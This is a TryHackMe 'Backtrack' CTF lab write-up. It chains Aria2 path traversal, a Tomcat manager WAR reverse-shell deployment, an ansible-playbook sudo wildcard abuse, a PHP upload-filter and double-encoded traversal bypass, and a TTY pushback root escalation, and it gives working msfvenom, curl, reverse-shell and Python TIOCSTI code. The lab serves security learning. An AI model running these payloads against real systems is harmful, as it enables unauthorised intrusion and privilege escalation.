---
title: backtrack
---

{% raw %}

# Backtrack Writeup TryHackMe

<script src="https://tryhackme.com/badge/t/e8461900c0f93514be45432d2b0c91d066f766fa08efd9e15fb81297cda70df69d48b18d22a92f32987a53c1733e3ca4?theme=dark"></script>

[Room Link](https://tryhackme.com/room/backtrack) | [Back to index](https://whitecapp.github.io/Wcap/writeups/)

## 0 Overview

This room explores a multi-stage Linux exploitation scenario involving Aria2 path traversal for credential disclosure, Tomcat manager-script WAR deployment for initial foothold, and privilege escalation through ansible-playbook sudo abuse, double URL-encoded path traversal file upload, and TTY pushback for suid bit exploitation.

## 1 Services Enumeration

```bash
sudo nmap -p- -sC -sS -sV -oN nmap.txt backtrack.thm
```

```bash
PORT     STATE SERVICE         REASON         VERSION
22/tcp   open  ssh             syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 55:41:5a:65:e3:d8:c2:4f:59:a1:68:b6:79:8a:e3:fb (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDzPMYVGNn9fk2sUO4qG8t3GP/3ztCkoIRFTSFwnaHtRTiIe8s3ulwJkAyTZHSmedBOMihmyWyEmA44uxY4kUZEiba8R+c7aWHjTvD04VcKWPgVg1URPWMTHyxUcwKGnoh8n6VwM283+/4f2g2GSj2pVbacoV3xfDo8L4PshyfHK7dEd2qnQv9Yge3p5Aw/1Q7w1eaMZnaoicgzDgjhvqrRcS/DRcp3Lwoz6fGQW2/vFxW7d5aisTslKxRPslTy/Vrgprb7I+D9kdGEFqW/DXDfZLo+4O0woecE6+qSYPbIAjvIao25MTR8xHOFR0sCtyVfehEXYxvJ0fsqBG4yp/y15eDT3MSYevdvhHH1ZLejV66zILbPqUhzFBuMW1U6PKvSNPiQdzlnIRpD8ZQN7KJI8Y6zlHgoh8iu7+PgcUQNixYrX1GhMCYwNGHQlLOLriVRzhScZV3ObH1V8+g8I2sc3WZ54G2XUqZX+pN3ugjN1L5mo8mht1m7ZME+W9if37U=
|   256 79:8a:12:64:cc:5c:d2:b7:38:dd:4f:07:76:4f:92:e2 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBJfVuy7uiXVmzWVPtY/BYF+RZF36ZR8rh7wxeZi7yeOdWd06henZf8z5rYfalc0YHr6kE3clVa0jq+pF64w/lso=
|   256 ce:e2:28:01:5f:0f:6a:77:df:1e:0a:79:df:9a:54:47 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHMk87a1jTdUzEWZNm/XtZKIto5reBlJr75kFdCKXscp
8080/tcp open  http            syn-ack ttl 63 Apache Tomcat 8.5.93
|_http-title: Apache Tomcat/8.5.93
|_http-favicon: Apache Tomcat
| http-methods: 
|_  Supported Methods: GET HEAD POST
8888/tcp open  sun-answerbook? syn-ack ttl 63
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 200 OK
|     Content-Type: text/html
|     Date: Tue, 06 May 2025 06:10:28 GMT
|     Connection: close
|     <!doctype html>
|     <html>
|     <!-- {{{ head -->
|     <head>
|     <link rel="icon" href="../favicon.ico" />
|     <meta charset="utf-8">
|     <meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
|     <meta name="viewport" content="width=device-width, initial-scale=1.0">
|     <meta name="theme-color" content="#0A8476">
|     <title ng-bind="$root.pageTitle">Aria2 WebUI</title>
|     <link rel="stylesheet" type="text/css" href="https://fonts.googleapis.com/css?family=Lato:400,700">
|     <link href="app.css" rel="stylesheet"><script type="text/javascript" src="vendor.js"></script><script type="text/javascript" src="app.js"></script></head>
|     <!-- }}} -->
|     <body ng-controller="MainCtrl" ng-cloak>
|     <!-- {{{ Icons -->
|     <svg aria-hidden="true" style="position: absolute; width: 0; height: 0; overflow: hidden;" version="1.1" xm
|   HTTPOptions: 
|     HTTP/1.1 200 OK
|     Content-Type: text/html
|     Date: Tue, 06 May 2025 06:10:29 GMT
|     Connection: close
|     <!doctype html>
|     <html>
|     <!-- {{{ head -->
|     <head>
|     <link rel="icon" href="../favicon.ico" />
|     <meta charset="utf-8">
|     <meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
|     <meta name="viewport" content="width=device-width, initial-scale=1.0">
|     <meta name="theme-color" content="#0A8476">
|     <title ng-bind="$root.pageTitle">Aria2 WebUI</title>
|     <link rel="stylesheet" type="text/css" href="https://fonts.googleapis.com/css?family=Lato:400,700">
|     <link href="app.css" rel="stylesheet"><script type="text/javascript" src="vendor.js"></script><script type="text/javascript" src="app.js"></script></head>
|     <!-- }}} -->
|     <body ng-controller="MainCtrl" ng-cloak>
|     <!-- {{{ Icons -->
|_    <svg aria-hidden="true" style="position: absolute; width: 0; height: 0; overflow: hidden;" version="1.1" xm
```

## 2 Foothold

### 2.1 Aria2 Path Trasversal

Port `8888` serves an *Aria2* instance, an online RPC download dashboard. Settings pannel leaks the current version number `1.35.0`, which is affected by a *path trasversal* vulnerability ([CVE-2023-39141](https://gist.github.com/JafarAkhondali/528fe6c548b78f454911fb866b23f66e)).

![](images/2026-12-22_19-34.png)

Nmap reports that port `8080` is running Apache Tomcat 8.5.93, so I tried to read with path trasversal all its configuration files; finally I found `/opt/tomcat/conf/tomcat-users.xml`, which contains http basic authentication credentials for *manager-script* role.

![](images/2026-12-22_19-41.png)

Also `/opt/tomcat/` contains the first flag (`flag1.txt`):

<img title="" src="images/2026-12-22_22-23.png" alt="" width="678">

### 2.2 Tomcat Exploitation

`manager-script` role in Tomcat is authorized to access `/manager/text/`, an http end-point which allows script based administration. Following Tomcat documentation, I found out that this role is also allowed to upload arbitrary `.war` scripts using `/manager/text/deploy?path=<arg>?update=true` URI. So I was able to deploy a reverse shell by doing the following:

```bash
# start a nc listener
nc -lvnp 4444

# on another terminal:

# create the reverse shell payload
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<YOUR IP> LPORT=4444 -f war > shell.war

# upload the shell via deploy end-point
curl -u '<tomcat_username>:<redacted_password>' --upload-file shell.war \
  'http://backtrack.thm:8080/manager/text/deploy?path=/shell&update=true'

# confirm the shell upload (non-empty result)
curl -u '<tomcat_username>:<redacted_password>' \
    'http://backtrack.thm:8080/manager/text/list' | grep shell

# opening http://backtrack.thm:8080/shell in browser starts the shell
```

![](images/2026-12-22_20-07.png)

## 3 Privilege Escalation

### 3.1 From tomcat to wilbur

After upgrading the shell following [this](https://zweilosec.github.io/posts/upgrade-linux-shell/) tutorial, I discovered what follows:

![](images/2026-12-22_20-13.png)

`ansible-playbook` is a tool for executing structured tasks written in `.yml` format. So the idea here it's to exploit the `*` wildcard to execute any task file as user wilbur.

First of all, I created `/tmp/rev.yml` file, with the following content: 

```yml
- hosts: localhost
  tasks:
    - name: getShell
      command: bash /tmp/script.sh
```

Then I created `/tmp/script.sh`, which creates a suid bash copy:

```bash
# script.sh executed by wilbur

cp /bin/bash /tmp/bash
chmod 4777 /tmp/bash
```

Finally, after `chmod +x /tmp/rev.yml && chmod +x /tmp/script.sh`, I got wilbur shell by doing the following:

![](images/2026-12-22_20-41.png)

### 3.2 From wilbur to orville

In wilbur's home directory I found two interesting files: `from_orville.txt` (which contains orville's web credentials) and `.just_in_case.txt` (which contains a working ssh password for user wilbur).

![](images/2026-12-22_21-25.png)

However, orville's password does not work to su into this user; after further enumeration I found this:

![](images/2026-12-22_21-46.png)

To enumerate this service I forwarded the port to local port `1234` via ssh:

```bash
ssh -L 1234:localhost:80 wilbur@backtrack.thm # use .just_in_case.txt pass
```

Now, navigating to http://localhost:1234 gets the following page:

![](images/2026-12-22_21-50.png)

Logging in using orville's credentials (found in previous file) grant access to `dashboard.php` page, which allow image uploads. 

The idea here is trying to upload a [php reverse shell](https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/refs/heads/master/php-reverse-shell.php). However the page filters `.php` extensions; It is possible to bypass this filter renaming the file with a `.png.php` extension.

```bash
dirsearch -u http://localhost:1234/
```

returns `/uploads` page as open. However files in this URI are not executed as php files. To bypass this restriction I tried to save the file inside the web-app root directory, changing the `filename` POST parameter via burpsuite. After some attempts I discovered this was possible double URL encoding `../` (`%252e%252e%252f`)

![](images/2026-12-22_22-15.png)

Then I was able to nagivate to http://localhost:1234/shell.png.php while having a netcat listener open, in order to obtain a reverse shell as orville.

![](images/2026-12-22_22-17.png)

Finally in `/home/orville` we can find the second flag:

![](images/2026-12-22_22-24.png)

### 3.3 From orville to root

Inside orville's home directory there is a `web_snapshot.zip` file, which is a current backup of port 80 web app. However it does not contain anything useful. 

Since there is no cronjob to running the backup service I imported [pspy64](https://github.com/DominicBreuker/pspy) using wget, in order to analyze how is this backup created. This is what I found:

![](images/2026-12-23_12-03.png)

As you can see, root user ran some commands, then `su - orville` and then came back to root shell. 

*Note: you can find the difference between `su` and `su -` in this [link](https://www.geeksforgeeks.org/linux-unix/difference-between-su-and-su-command-in-linux/).*

The idea here is to exploit [TTY pushback]((https://www.errno.fr/TTYPushback.html)), to make root user execute arbitrary code (written inside `.bashrc`):

```python
#!/usr/bin/env python3
# /home/orville/backroot.py

import fcntl
import termios
import os
import signal

os.kill(os.getppid(), signal.SIGSTOP)

for char in 'chmod +s /bin/bash\n':
    fcntl.ioctl(0, termios.TIOCSTI, char)
```

```bash
echo 'python3 /home/orville/backroot.py' >> /home/orville/.bashrc && chmod +x /home/orville\
 && chmod +x /home/orville/backroot.py
```

Now, after some time the backup job should be executed, so root user will run `su - orville`, therefore executing `backroot.py` as root, granting a suid bit on `/bin/bash`:

![](images/2026-12-23_12-27.png)

{% endraw %}
